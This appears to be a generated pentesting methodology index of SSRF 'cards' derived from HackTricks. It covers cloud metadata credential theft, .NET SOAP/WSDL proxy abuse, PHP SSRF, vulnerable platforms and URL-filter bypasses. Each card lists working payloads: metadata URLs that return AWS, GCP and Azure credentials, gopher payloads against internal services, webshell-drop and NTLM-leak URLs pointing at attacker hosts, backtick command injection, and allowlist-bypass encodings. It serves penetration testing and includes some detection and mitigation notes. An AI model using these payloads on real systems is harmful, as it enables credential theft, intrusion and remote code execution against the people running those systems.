- `parameter-pollution.md` — primary home: `parameter-pollution` skill
- `pdf-injection.md` — primary home: `pdf-injection` skill
- `php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md` — primary home: `rce` skill
- `postgresql-injection.md` — primary home: `sqli` skill
- `server-side-inclusion-edge-side-inclusion-injection.md` — primary home: `ssi-esi-injection` skill
- `server-side-javascript-injection.md` — primary home: `rce` skill
- `server-side-xss-dynamic-pdf.md` — primary home: `xss` skill
- `timing-attacks.md` — primary home: `timing-attacks` skill
- `web-api-pentesting.md` — primary home: `api-misconfig` skill
- `websocket-attacks.md` — primary home: `websocket` skill
- `xslt-server-side-injection-extensible-stylesheet-language-transformations.md` — primary home: `ssti` skill
- `xss-in-markdown.md` — primary home: `xss` skill
- `xss-information-exfiltration-payload.md` — primary home: `xss` skill
- `xxe-xee-xml-external-entity.md` — primary home: `xxe` skill

## Cards

<!-- card:cloud-ssrf.md -->
### ▸ Cloud SSRF to Metadata Credential Theft
*source: `methodology/cards/vuln/cloud-ssrf.md`*

# Cloud SSRF to Metadata Credential Theft

`pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf.md)

> An SSRF (or file-read) primitive against a cloud-hosted workload lets an attacker reach the instance metadata service (169.254.169.254 and friends) to steal IAM/managed-identity credentials or tokens and pivot into the cloud account.

## Fire when you see (fingerprints)
- App is hosted on a cloud provider (AWS EC2/ECS/EKS/Lambda/Beanstalk, GCP GCE/Cloud Run/Functions, Azure VM/App Service, DigitalOcean, Oracle, Alibaba, IBM)
- A URL-fetcher / webhook / image importer / PDF generator / URL preview that accepts attacker-supplied URLs or IPs
- SSRF sink accepts IPv6 literals or alternate IP encodings (decimal/hex/octal)
- Path traversal / LFI able to read file:///proc/self/environ or projected service-account token files
- Error pages / stack traces that print environment variables (Lambda cred leak)
- Azure env vars IDENTITY_HEADER + IDENTITY_ENDPOINT present, or /opt/microsoft folder


## Detection
- Point the sink at http://169.254.169.254/ (AWS/Azure/DO/Alibaba 100.100.100.200/Oracle) and observe metadata response
- AWS: GET http://169.254.169.254/latest/meta-data/iam/security-credentials/ ; if IMDSv2 enforced, PUT token first
- GCP: curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/ (beta path v1beta1 needs no header)
- Azure: GET http://169.254.169.254/metadata/instance?api-version=... with header Metadata:true (instanceinfo path needs no header)
- Check AWS_CONTAINER_CREDENTIALS_RELATIVE_URI / _FULL_URI env for ECS/EKS cred endpoints
- Validate stolen GCP token scope: GET https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=...


## Exploitation
- AWS EC2 IMDSv1: single GET to /latest/meta-data/iam/security-credentials/<role> returns AccessKeyId/SecretAccessKey/Token
- AWS IMDSv2: PUT /latest/api/token with X-aws-ec2-metadata-token-ttl-seconds then GET with X-aws-ec2-metadata-token header
- AWS ECS: read AWS_CONTAINER_CREDENTIALS_RELATIVE_URI (via /proc/self/environ) then GET http://169.254.170.2$URI
- AWS EKS Pod Identity: read AWS_CONTAINER_CREDENTIALS_FULL_URI + token file, GET http://169.254.170.23/v1/credentials with Authorization header
- AWS Lambda: creds in env vars (AWS_SESSION_TOKEN etc.) via file:///proc/self/environ; event data at http://localhost:9001/2018-06-01/runtime/invocation/next; or trigger error to leak env in stack trace
- GCP: fetch service-account token at /instance/service-accounts/default/token; Cloud Run/Functions-2nd-gen also fetch audience-bound identity token via ?audience=...
- GCP persistence: use compute-scoped token to POST setCommonInstanceMetadata adding an SSH key
- Azure: GET /metadata/identity/oauth2/token?resource=https://management.azure.com/ (or graph/vault/storage) with Metadata:true to mint managed-identity tokens; enumerate attached identities via WireServer 168.63.129.16 ?comp=goalstate
- Azure App/Functions: use IDENTITY_ENDPOINT + X-IDENTITY-HEADER to mint tokens
- Use stolen creds: configure AWS CLI profile (needs aws_session_token), gcloud CLOUDSDK_AUTH_ACCESS_TOKEN, or az; then enumerate/escalate with Pacu


## Escalation
- Load stolen IAM creds into AWS CLI / Pacu to enumerate permissions and privilege-escalate across the account
- GCP: add SSH key via setCommonInstanceMetadata for host access; use audience-bound ID token to reach private Cloud Run / IAP-protected backends
- Azure: management/graph/vault/storage tokens -> read Key Vault secrets, storage, impersonate all managed identities attached to the VM
- Pivot container cred + EC2 cred when metadata reachable from container (IMDSv2 hop limit permitting)


## Bypasses
- IPv6 metadata endpoint http://[fd00:ec2::254]/ bypasses denylists that only block 169.254.169.254 and its decimal/hex/octal forms (Nitro, IMDSv6 must be enabled)
- EKS Pod Identity IPv6 [fd00:ec2::23] missed by filters blocking only 169.254.170.23
- Alternate IP encodings (decimal/hex/octal) per URL Format Bypass page
- Azure /metadata/v1/instanceinfo and instanceinfo IPv4 path do NOT require the Metadata:true header (useful when header injection impossible)
- GCP v1beta1 path requires no Metadata-Flavor header
- Hardened services (IMDSv2, Azure, Oracle IMDSv2 /opc/v2 Bearer Oracle) reject X-Forwarded-For/Forwarded/X-Forwarded-Host, so proxy-pattern SSRF is blocked there


## Payloads
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://[fd00:ec2::254]/latest/meta-data/iam/security-credentials/
http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token  (Metadata-Flavor: Google)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/identity?audience=https://TARGET.run.app
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2021-12-13&resource=https://management.azure.com/  (Metadata:true)
http://169.254.169.254/metadata/v1/instanceinfo  (no header)
http://localhost:9001/2018-06-01/runtime/invocation/next  (Lambda event data)
curl -H 'x-ms-version: 2012-11-30' http://168.63.129.16/?comp=goalstate
http://169.254.169.254/opc/v2/instance/  (Authorization: Bearer Oracle)
http://100.100.100.200/latest/meta-data/  (Alibaba)
```


## Tools
- PACU (github.com/RhinoSecurityLabs/pacu)
- aws CLI (profile with aws_session_token)
- gcloud (CLOUDSDK_AUTH_ACCESS_TOKEN)
- az CLI (az vm identity show, az identity list)
- curl / wget


## Notes
- IMDSv2 PUT response has hop limit of 1 -> blocks access from a container inside the EC2 instance; also blocks token requests carrying X-Forwarded-For
- Digital Ocean has no role/SA credentials to steal (only instance metadata)
- IBM metadata is disabled by default
- aws_session_token is indispensable for the stolen-credential profile to work
- Azure VM can have 1 system-assigned + several user-assigned managed identities; selector object_id/client_id/msi_res_id picks one, omit for default
- WireServer/GoalState reliably reachable only from VM Agent / Run Command / Extensions context, not interactive SSH
- Kubernetes ETCD (127.0.0.1:2379), Docker socket (/var/run/docker.sock), Rancher metadata are additional internal SSRF targets


## Related
- ssrf-server-side-request-forgery (parent)
- url-format-bypass
- file-inclusion / LFI (file:///proc/self/environ)
- cloud pentesting (AWS/GCP/Azure privesc)

---

<!-- card:dotnet-soap-wsdl-client-exploitation.md -->
### ▸ .NET SOAP/WSDL Client Proxy Abuse
*source: `methodology/cards/vuln/dotnet-soap-wsdl-client-exploitation.md`*

# .NET SOAP/WSDL Client Proxy Abuse

`network-services-pentesting/pentesting-web/dotnet-soap-wsdl-client-exploitation.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/dotnet-soap-wsdl-client-exploitation.md)

> Attacker control over a .NET SOAP proxy Url or imported WSDL lets the scheme-agnostic HttpWebClientProtocol swap in file://, ftp:// or UNC handlers — turning SOAP calls into NTLM leaks, arbitrary file writes and pre-auth RCE via webshell drops.

## Fire when you see (fingerprints)
- App functionality that accepts a WSDL URL or lets users configure SOAP endpoints
- .NET products: Barracuda Service Center RMM (InvokeRemoteMethod), Ivanti EPM connectors, Umbraco 8 Forms datasources, SSIS, PowerShell New-WebServiceProxy
- Source contains ServiceDescriptionImporter, SoapHttpClientProtocol, HttpWebClientProtocol, DiscoveryClientProtocol, New-WebServiceProxy
- Runtime error: "Client found response content type of 'application/octet-stream', but expected 'text/xml'" after a SOAP call
- User-controllable proxy Url setter / config value / DB row


## Detection
- Static grep for ServiceDescriptionImporter, SoapHttpClientProtocol, HttpWebClientProtocol, New-WebServiceProxy and trace how Url / WSDL input is sourced
- Instrument proxy creation to log schemes; alert on file/ftp/UNC Url values
- Monitor for 'application/octet-stream vs text/xml' error as IOC of a file-write write having occurred
- Watch for unexpected .aspx/.cshtml/.ps1 writes under app directories by the web service identity
- Network: SMB connections initiated by web servers to external infra; sudden temp proxy DLL compilation


## Exploitation
- Primitive 1 - NTLM capture/relay: set proxy Url to UNC file://attacker.local/sink/payload; CLR opens via SMB with integrated auth, leaking NTLM challenge/response
- Primitive 2 - arbitrary file write: set Url=file:///inetpub/wwwroot/poc.aspx, invoke any SOAP method; entire SOAP envelope (XML) is written/overwritten to that path
- WSDL import abuse: host malicious WSDL whose soap:address/soap12:address location becomes base.Url (file:// or UNC); ServiceDescriptionImporter generates proxy, CodeDOM compiles, reflection invokes method
- Complex-type serialization: define WSDL structs that XmlSerializer re-emits as attacker-chosen elements, e.g. <script runat="server"> for ASPX webshell, with Url pointing at webroot shell.aspx
- Namespace injection: payloads encoded in WSDL namespace URI query strings (xmlns:tns="http://host/service?x=@{...}") are copied verbatim into SOAP envelope -> CSHTML Razor / PowerShell drops without parameter control


## Escalation
- NTLM leak -> offline cracking or SMB/HTTP relay when signing/EPA absent
- File write -> drop webshell -> RCE (browse poc.aspx?cmd=whoami)
- Pre-auth unauthenticated SOAP call + malicious WSDL -> webshell -> arbitrary cmd.exe (Barracuda CVE-2025-34392)


## Bypasses
- HttpWebClientProtocol.GetWebRequest() returns the original WebRequest even when the 'as HttpWebRequest' cast fails -> no scheme enforcement
- No scheme validation on WSDL-supplied soap:address -> every generated proxy inherits the flaw
- Scalar string fields are XML-entity-encoded (so plain <script> via string args needs complex-type or namespace tricks)


## Payloads
```
Url = "file://attacker.local/sink/payload" (NTLM leak)
Url = "file:///inetpub/wwwroot/poc.aspx" (file write)
WSDL complex type serializing to <script runat="server"> // Request.QueryString["cmd"] </script>
WSDL namespace xmlns:tns="http://host/service?x=@{...razor/ps...}"
soap12:address location="file:///Program Files/.../SCMessaging/poc.aspx" (Barracuda CVE-2025-34392)
```


## Tools
- ServiceDescriptionImporter / ServiceDescription.Read (abused)
- PowerShell New-WebServiceProxy
- SMB capture/relay tooling (Responder/ntlmrelayx-class, implied)


## Notes
- Applies to ANY .NET SOAP/HTTP proxy path accepting user input, even where only NTLM leak (no RCE) is reachable
- React rejects simultaneous children+dangerouslySetInnerHTML analogy n/a — mitigation: enforce Uri.Scheme == Http/Https before invoking proxy, sanitize/allowlist WSDL, separate data vs executable write volumes, harden outbound SMB


## Related
- CVE-2025-34392 (Barracuda Service Center RMM)
- Ivanti EPM
- Umbraco 8 Forms
- watchTowr SOAPwn research

---

<!-- card:php-ssrf.md -->
### ▸ PHP SSRF via URL-aware functions
*source: `methodology/cards/vuln/php-ssrf.md`*

# PHP SSRF via URL-aware functions

`network-services-pentesting/pentesting-web/php-tricks-esp/php-ssrf.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-ssrf.md)

> PHP filesystem functions that accept URL wrappers (file_get_contents, fopen, file, md5_file) turn an unvalidated attacker URL into SSRF, with WordPress DNS-rebinding and historical CRLF header-injection variants.

## Fire when you see (fingerprints)
- PHP backend passing user-controlled URLs into file_get_contents()/fopen()/file()/md5_file()
- allow_url_fopen / URL-aware wrappers enabled
- WordPress using wp_safe_remote_get/post/head/request, download_url(), wp_remote_fopen(), WP_oEmbed::discover(), WP_REST_URL_Details_Controller::get_remote_url()
- Features: URL preview/fetch, oEmbed discovery, remote file import, avatar-by-URL
- PHP HTTP stream wrapper usage with a controllable 'from' INI directive


## Detection
- Supply http://127.0.0.1:<port> or an OOB/collaborator URL to a fetch parameter and watch for inbound connection
- For WP DNS rebinding: serve a hostname whose DNS answer flips from an allowed IP (at validation time) to an internal IP (at request time); verify exact WP + HTTP-library versions first
- For CRLF: test only against an isolated target — inject \r\n via the 'from' INI setting into outbound headers


## Exploitation
- file_get_contents('http://127.0.0.1:8081') and equivalents reach internal services
- WordPress SSRF: bypass wp_http_validate_url()/wp_safe_remote_get() via DNS rebinding (TOCTOU between validation and connection) — version-dependent (Patchstack)
- Historical CRLF header injection via ini_set('from', "Hi\r\nInjected: ...") on the HTTP stream wrapper (PHP bug #81680), injecting extra request headers
- Abuse app code that copies untrusted input into stream_context_create() http header strings


## Escalation
- Reach internal-only services / localhost ports
- CRLF to inject arbitrary outbound request headers (smuggle additional headers into the backend fetch)
- Cloud metadata reach where internal addressing permits (DNS rebinding bypass of SSRF allowlists)


## Bypasses
- DNS rebinding to defeat wp_http_validate_url() allowlist (resolve allowed during validation, internal during fetch)
- JPEG/CRLF header injection via 'from' INI on patched-vs-unpatched runtimes


## Payloads
```
file_get_contents("http://127.0.0.1:8081"); fopen(...); file(...); md5_file(...)
ini_set("from", "Hi\r\nInjected: I HAVE IT"); file_get_contents("http://127.0.0.1:8081");
stream_context_create(['http'=>['header'=>"...\r\n"]]) with attacker-tainted header
```


## Notes
- Header-injection and rebinding behaviors are version-dependent; do not assume on patched runtimes
- Setting stream-context headers is legitimate — dangerous only when untrusted input lands in the header string


## Related
- network-services-pentesting/pentesting-web/php-tricks-esp
- SSRF
- DNS rebinding
- CRLF injection
- pentesting WordPress

---

<!-- card:ssrf-server-side-request-forgery.md -->
### ▸ SSRF (Server-Side Request Forgery)
*source: `methodology/cards/vuln/ssrf-server-side-request-forgery.md`*

# SSRF (Server-Side Request Forgery)

`pentesting-web/ssrf-server-side-request-forgery/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssrf-server-side-request-forgery/README.md)

> Attacker coerces a server-side app into issuing attacker-chosen requests, reaching internal hosts, cloud metadata, loopback services and non-HTTP protocols for info-leak, RCE and credential theft.

## Fire when you see (fingerprints)
- Parameters taking a URL/host: url=, uri=, dest=, redirect=, path=, feed=, host=, port=, to=, img=, domain=, callback=, webhook_url
- Features that fetch remote content: URL preview/unfurl, image importer, PDF/report generator, favicon/thumbnail fetcher, SSO/OIDC metadata, webhook sender, LESS/CSS compiler
- Server-side analytics logging the Referer header (visits external links)
- Reverse proxy / SNI proxy configs (nginx stream ssl_preread proxy_pass $ssl_preread_server_name)
- mTLS endpoints on Java (AIA CA Issuers fetch during handshake)
- HTML-to-PDF stacks (TCPDF, spipu/html2pdf) rendering user HTML with <img>/<link>
- Reverse proxy accepting absolute-form request line (GET http://host/ HTTP/1.1)
- HTTP/2 front-ends (Envoy allow_connect, Apache mod_proxy_connect) accepting CONNECT
- Filename/path parsers that act as mini-languages (CFITSIO extended filename syntax)
- TURN/WebRTC credentials issued to users (calls/meetings features)


## Detection
- Capture an out-of-band interaction first: Burp Collaborator, interactsh, webhook.site, pingb, canarytokens, requestrepo — point the fetch at your OOB host and watch for HTTP/DNS hit
- Burp plugin Collaborator Everywhere to surface Referer-header SSRF across the app
- Time-based oracle: measure response time to infer whether an internal resource exists/port is open
- Blind-to-visible: send 305-310 weird redirect codes to trip app wrappers into dumping the full redirect chain + final body (Assetnote redirect-loop technique)
- HTTP/2 CONNECT probe: HEADERS frame with only :method CONNECT and :authority 127.0.0.1:22 (and internal ranges, 169.254.169.254:80); :status 200 = reachable, 503 + RST_STREAM(CONNECT_ERROR) = closed
- Absolute-URL proxy probe: GET http://127.0.0.1:8080/ HTTP/1.1 with bogus Host — upstream response instead of 400 = open forward proxy
- For filename-DSL sinks: test whether parser accepts scheme prefixes, outfile/redirection clauses, selectors, filters, CR/LF


## Exploitation
- Whitelist bypass via open redirect on the same domain (server follows redirect to internal resource)
- Protocol abuse: file:// (/etc/passwd), dict://, sftp://, tftp://, ldap://, gopher:// (arbitrary TCP to any service), smtp on localhost:25 to leak internal domain
- Gopher to talk to internal TCP services (MySQL, PostgreSQL, FastCGI, Redis, Zabbix, Memcache, Java RMI, MongoDB, WinRM/WSMan) — craft with Gopherus / remote-method-guesser
- SNI proxy abuse: put internal.host.com in TLS SNI (openssl s_client -servername) to route to arbitrary backend
- Java mTLS AIA CA Issuers: client cert embeds attacker AIA URI, server dereferences it during handshake before any HTTP logic (needs -Dcom.sun.security.enableAIAcaIssuers=true)
- LESS @import (inline) server-side compiler fetches and embeds remote resource
- HTML-to-PDF: inject <img>/<link href> pointing at internal/loopback/metadata; PDF worker resolves them server-side (blind SSRF gadget)
- HTTP-parser inconsistencies: Flask @evildomain.com (username trick), Spring Boot ;@evil.com/url, PHP *@0xa9fea9fe/ (dotless-hex IP)
- Open forward-proxy via absolute-form request line and HTTP/2 CONNECT stream tunnelling (parallel internal scanning)
- CFITSIO filename DSL: http:// prefix + outfile (/path) persists fetched bytes locally; CR/LF to inject Metadata-Flavor header for GCP metadata; root:// write backend for exfil
- Command injection via backtick in URL param: url=http://x.collab.net?`whoami`
- PDF renderers execute JS supplied in the document (server-side XSS → SSRF)


## Escalation
- Cloud metadata: 169.254.169.254 (AWS/GCP/Azure) → IAM creds/tokens; GCP needs Metadata-Flavor: Google header (inject via CR/LF or gopher)
- Gopher → full RCE against internal services (e.g. WinRM/WSMan SOAP ExecuteShellCommand payload, Redis, FastCGI)
- SSRF → DoS: many sessions downloading heavy files; Java AIA file:///dev/urandom pins a CPU core
- DNS rebinding + TLS session ID/ticket to make a bot attack its own localhost services (memcache:11211) — TLS-poison tool
- Blind→full-read via absolute-URL open proxy streaming internal responses back
- Chain with upload endpoints as a pivot to reach intra-host services


## Bypasses
- Open redirect on trusted domain to escape whitelist
- curl URL globbing to bypass WAF path filters (file:///app/{.}./{.}./{...})
- HTTP parser inconsistencies (@ , ;@ , *@ , dotless-hex IPs)
- CR/LF header injection inside filename-derived requests
- 305-310 redirect codes to defeat response-format gating in blind SSRF
- url-format-bypass.md (separate HackTricks page) for whitelisted-domain bypass compilation


## Payloads
```
file:///etc/passwd
dict://host:port/d:word:db:n
gopher://127.0.0.1:25/xHELO%20localhost%250d%250aMAIL%20FROM...
gopher://0.0.0.0:27017/_<hex MongoDB insert admin user>
openssl s_client -connect target:443 -servername internal.host.com -crlf
GET ;@evil.com/url HTTP/1.1 (Spring) / GET @evil.com/ (Flask) / GET *@0xa9fea9fe/ (PHP)
GET http://127.0.0.1:8080/ HTTP/1.1\r\nHost: whatever (absolute-form open proxy)
HTTP/2 HEADERS :method CONNECT :authority 127.0.0.1:22
https://attacker.example/payload(/var/www/html/grabbed.bin) (CFITSIO outfile)
$'http://169.254.169.254/computeMetadata/v1/.../token HTTP/1.1\nMetadata-Flavor: Google\nfoo:(/tmp/gcp-token.txt)'
url=http://x.burpcollaborator.net?`whoami`
<img src="http://127.0.0.1:8080/healthz"><link rel=stylesheet href="http://10.0.0.5/admin"> (HTML-to-PDF)
```


## Tools
- Burp Collaborator
- interactsh
- webhook.site / requestrepo / canarytokens / pingb
- Collaborator Everywhere (Burp)
- Gopherus
- remote-method-guesser
- SSRFMap
- SSRF Proxy (bcoles)
- Singularity of Origin (DNS rebinding)
- HTTP2-CONNECT-Tunnel (fl0mb)
- TLS-poison (jmdx)
- JDumpSpider / VisualVM (for heap creds post-SSRF)


## Notes
- Blind SSRF only reliably exploits well-known vulns since response is unseen — lean on OOB, timing, and status-code tricks
- Source-review angle (CVE-2024-28110 cloudevents-go): SDK constructed with WithRoundTripper mutated shared http.DefaultClient, leaking creds to unrelated requests — trace transport/credential ownership; require an actual shared-instance path before claiming exposure
- Treat filename/path parsers as SSRF-capable interpreters, not safe file opens
- Mitigation signals: fits_open_diskfile/datafile literal-path APIs, Vary handling, network-sandboxed renderers


## Diagrams to review (not in text)
- `../../images/image (1201).png` — Spring Boot proxy code vulnerable to the ';@' pathname-interpretation SSRF; look at how the request path is parsed/forwarded to confirm the matrix-parameter (;) then @-host injection point
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1201).png


## Related
- cors-bypass.md (DNS rebinding for CORS/SOP bypass)
- ssrf-server-side-request-forgery/url-format-bypass.md
- ssrf-server-side-request-forgery/cloud-ssrf.md
- network-services-pentesting/pentesting-web/spring-actuators.md (Spring ;@ SSRF)
- network-services-pentesting/pentesting-web/wsgi.md (uWSGI gopher)
- network-services-pentesting/3478-pentesting-turn.md
- xss-cross-site-scripting/server-side-xss-dynamic-pdf.md
- file-inclusion/README.md (HTML-to-PDF path traversal)



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Wget file upload SSRF trick (../file-upload/index.html#wget-file-upload-ssrf-trick) — RAW links it as its own SSRF primitive (abusing a server-side `wget` fetch via file upload); card has no mention. Add a one-line pointer under Exploitation.
- SSRF PHP Functions page (php-ssrf.md) — RAW points to a dedicated list of vulnerable PHP and WordPress functions (e.g. functions that trigger server-side fetches, WP pingback/XML-RPC SSRF). Card only has the generic PHP open-proxy *@dotless-hex trick, not the vulnerable-function family. Add a pointer to php-ssrf / WordPress pingback SSRF.

---

<!-- card:ssrf-vulnerable-platforms.md -->
### ▸ SSRF Vulnerable Platforms & Features
*source: `methodology/cards/vuln/ssrf-vulnerable-platforms.md`*

# SSRF Vulnerable Platforms & Features

`pentesting-web/ssrf-server-side-request-forgery/ssrf-vulnerable-platforms.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssrf-server-side-request-forgery/ssrf-vulnerable-platforms.md)

> Catalogue of app features that reliably turn blind SSRF into a useful pivot - webhooks, HTML-to-PDF/headless renderers, importers/image proxies/_next/image, AI/OCR pipelines - plus internal-platform canaries and blind-to-readable upgrade tricks.

## Fire when you see (fingerprints)
- User-registerable callback/webhook URL that the server fetches later (SaaS dashboards, Git services, on-call, crawlers, automation)
- HTML-to-PDF / screenshot / preview-card / headless-browser render features (invoice, receipt, report export, print-to-PDF)
- Remote-content fetchers: repo import/mirror, avatar-from-URL, image fetch/resize/optimize, link preview/unfurl, feed readers, markdown previewers
- Next.js _next/image endpoint (?url=&w=&q=) and Server Actions
- AI/OCR/image-generation pipelines that fetch a URL then pass bytes downstream
- Fields controlling fetched-byte handling: mime_type, content_type, file_type, parser, mode, format


## Detection
- Confirm an outbound request exists via OAST (Interactsh / Burp Collaborator / webhook.site)
- Identify fetch origin: target backend (real SSRF) vs third-party provider (originates from provider, can't reach target localhost/RFC1918/metadata) vs browser (not SSRF) - compare source IP/ASN of callback to target infra, or read the code
- Probe webhook with custom headers / non-GET methods / raw body to widen impact
- For PDF/HTML renderers: embed asset URLs (img/link/iframe/script) pointing at internal services; even unreflected it's a blind gadget confirmable via OAST
- Error strings prove backend reach: DNS failures, TLS errors, 401 from metadata, scheme-parsing errors


## Exploitation
- Webhook workers commonly reach RFC1918/localhost/link-local metadata unless explicit SSRF protection; control of method/headers/body enables GCP metadata (Metadata-Flavor: Google), AWS IMDSv2 (PUT /latest/api/token), internal APIs trusting the platform
- Headless Chromium renderers execute JavaScript (more powerful than curl fetchers); asset URLs inside uploaded HTML/CSS suffice
- Next.js _next/image blind SSRF when remotePatterns too broad or allowed domain has open redirect; Server Actions full-read SSRF via crafted request + server-side redirect (fixed 14.1.1)
- Spray platform-specific canaries (Confluence/Jira/Jenkins/Solr/GitLab) rather than probing random ports


## Escalation
- Blind -> readable: point URL at harmless text endpoint (https://icanhazip.com), force downstream to treat response as text (mime_type=text/plain), read it rendered in generated image/OCR/preview/LLM output/PDF
- AI pattern: fetch attacker URL -> base64/attach -> send to model with attacker type metadata -> model output rendered back = response exfiltration
- Single-allowlist-then-follow-redirect: allowed.example/redirect?u=http://169.254.169.254/... bypasses one-time check
- Blind DNS-only SSRF still proves internal app/cloud-metadata reach -> credential theft / internal admin plane
- Pivot to cloud-ssrf.md (metadata) and url-format-bypass.md (allowlist bypass)


## Bypasses
- Open redirect on an allowlisted domain to reach internal/metadata
- Host header trust / internal rewrite step
- Resource assumed safe because it's an image/PDF/OpenGraph preview
- Alternative host representations for allowlists (see url-format-bypass.md)


## Payloads
```
http://127.0.0.1:2375/version (Docker) ; http://127.0.0.1:8500/v1/status/leader (Consul) ; http://127.0.0.1:8983/solr/admin/info/system ; http://127.0.0.1:9200/_cat/health
http://169.254.169.254/latest/meta-data/ ; http://metadata.google.internal/computeMetadata/v1/ ; http://169.254.170.2/v2/metadata
<img src="http://127.0.0.1:2375/version"> ; <iframe src="http://169.254.169.254/latest/meta-data/"> ; <script>fetch('http://127.0.0.1:8080/')</script>
/_next/image?url=https://allowed.example/redirect?u=http://169.254.169.254/latest/meta-data/&w=256&q=75
/rest/sharelinks/1.0/link?url=https://SSRF_CANARY/ (Confluence) ; /plugins/servlet/gadgets/makeRequest?url=https://SSRF_CANARY:443@example.com (Jira)
/securityRealm/user/admin/descriptorByName/org.jenkinsci.plugins.github.config.GitHubTokenCredentialsCreator/createTokenByPassword?apiUrl=http://SSRF_CANARY/%23&login=a&password=b (Jenkins)
/search?q=Apple&shards=http://SSRF_CANARY/solr/collection/config%23&stream.body={...} (Solr) ; /scrape?target=redis://127.0.0.1:7001&check-keys=* (GitLab redis exporter)
Go pprof: http://127.0.0.1:6060/debug/pprof/cmdline , /debug/pprof/goroutine?debug=1 , /debug/pprof/heap
```


## Tools
- Burp Collaborator / Interactsh / webhook.site (OAST)
- Gotenberg / wkhtmltopdf / Chromium wrappers (renderer targets)


## Notes
- Internal host naming to derive from DNS/certs/ELB/errors: jira, jenkins, grafana, solr, consul, redis, gitlab, argo, vault, kibana
- Evergreen internal targets: Docker (/containers/json,/services,/secrets), Consul (/v1/status/leader), Elasticsearch (/_cluster/health,/_cat/indices), Solr, Jenkins (/login,/script), Prometheus/exporters
- Workflow: confirm OAST -> identify fetch origin -> derive internal hostnames -> spray canaries -> fuzz downstream interpretation fields -> pivot
- Recent advisories: Grafana OnCall CVE-2024-5526, Gogs, Soft Serve, Firecrawl webhook SSRF; Next.js GHSA-fr5h-rqp8-mj6g
- Floor: non-destructive internal reachability only, no aggressive metadata/lateral movement


## Related
- README.md (SSRF basics, gopher, HTML-to-PDF gadgets)
- cloud-ssrf.md (cloud metadata endpoints)
- url-format-bypass.md (parser/allowlist bypass)
- ../../network-services-pentesting/pentesting-web/debug-and-admin-endpoints.md (Envoy/Prometheus/Consul admin)

---

<!-- card:url-format-bypass.md -->
### ▸ SSRF URL Format / Validation Bypass
*source: `methodology/cards/vuln/url-format-bypass.md`*

# SSRF URL Format / Validation Bypass

`pentesting-web/ssrf-server-side-request-forgery/url-format-bypass.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssrf-server-side-request-forgery/url-format-bypass.md)

> A catalogue of URL-parsing and encoding tricks to defeat SSRF allow/deny-list filters and reach localhost, cloud metadata and internal hosts despite a validator.

## Fire when you see (fingerprints)
- A URL/host/hostname parameter that the server fetches (url=, next=, redirect=, webhook, image import, PDF/preview fetcher)
- Allow-list or deny-list validation that blocks 127.0.0.1 / localhost / 169.254.169.254 / RFC1918 but still fetches other hosts
- Server stack where validator parser != HTTP-client parser (e.g. Python requests+urllib, Spring UriComponentsBuilder, Node ip/nossrf packages, libcurl)
- Validator checks the literal hostname string but not the resolved IP (enables DNS-based bypass)
- Fetcher follows HTTP redirects (302) returned by the fetched host


## Detection
- Submit benign external host, confirm server makes the outbound request (Collaborator/OOB) to establish the fetcher works
- Test each encoding family against the filter one at a time and compare blocked vs fetched responses
- For redirect bypass: point url param at an attacker server that 302s to 127.0.0.1/gopher and watch whether the internal target is reached
- For DNS rebinding: use attacker-authoritative zone with TTL 0, answer first lookup public then internal, log queries to confirm a second lookup happened
- Local client sanity check for IPv6 zone id: curl --noproxy '*' -g -v --max-time 3 'http://[fe80::1%25eth0]/'


## Exploitation
- Localhost reach via alternate IP representations: decimal (2130706433), octal (0177.0.0.1 / 017700000001), hex (0x7f000001), short-form (127.1, 0), IPv6 ([::], [0:0:0:0:0:ffff:127.0.0.1]), CIDR siblings
- Dot bypass with ideographic full-stop (127。0。0。1) and %E3%80%82 encoding
- Enclosed-alphanumeric unicode digits (①②⑦.⓪.⓪.⓪) for IPs and (ⒶⓉⓉⒶⒸⓀⒺⓡ.Ⓒⓞⓜ) for domains
- DNS names that resolve to internal IPs: localtest.me, nip.io, xip.io, spoofed.burpcollaborator.net, bugbounty.dod.network
- Domain-parser confusion between credentials/host: @attacker.com, {domain}@attacker.com, backslash, %00/%0A/%23 injection, fragment (#), parameter pollution (next=a&next=b)
- Backslash-trick: WHATWG treats \ == / for host/path transition while RFC3986 does not
- Spring '[' in userinfo returns a different host than browsers (CVE-2024-22243/-22262)
- colon+backslash confusion http://localhost:\@google.com/../ (CVE-2025-0454 autogpt)
- IPv6 zone-identifier %25 trick accepted by libcurl to pivot scoped link-local interfaces
- DNS rebinding in the validation->fetch window (server-side TOCTOU, distinct from browser SOP rebinding)


## Escalation
- Localhost reach -> cloud metadata (IMDS, incl. IPv6 [fd00:ec2::254] on Nitro)
- Redirect-follow bypass -> switch protocol to gopher:// -> blind SSRF to RCE (documented $15k case)
- Path/extension requirement bypass: #/expected/path, #.extension, ..%2f..%2f traversal to still hit the metadata path


## Bypasses
- Encoding families: decimal / octal / hex / mixed / added-zeros / unicode dot / enclosed-alphanumerics
- Domain-parser confusion, backslash-trick, square-bracket userinfo, null/CRLF injection in host
- Redirect-based filter bypass (filter on original request only)
- DNS rebinding and DNS-name-to-internal-IP resolution
- Resolved-IP mis-classification in library (ip isPublic 127.1, 012.1.2.3 CVE-2024-29415)


## Payloads
```
http://2130706433/ (=127.0.0.1)
http://0x7f000001/
http://0177.0000.0000.0001
http://[0:0:0:0:0:ffff:127.0.0.1]/thefile
http://localhost:\@google.com/../
https://example.com\[@internal
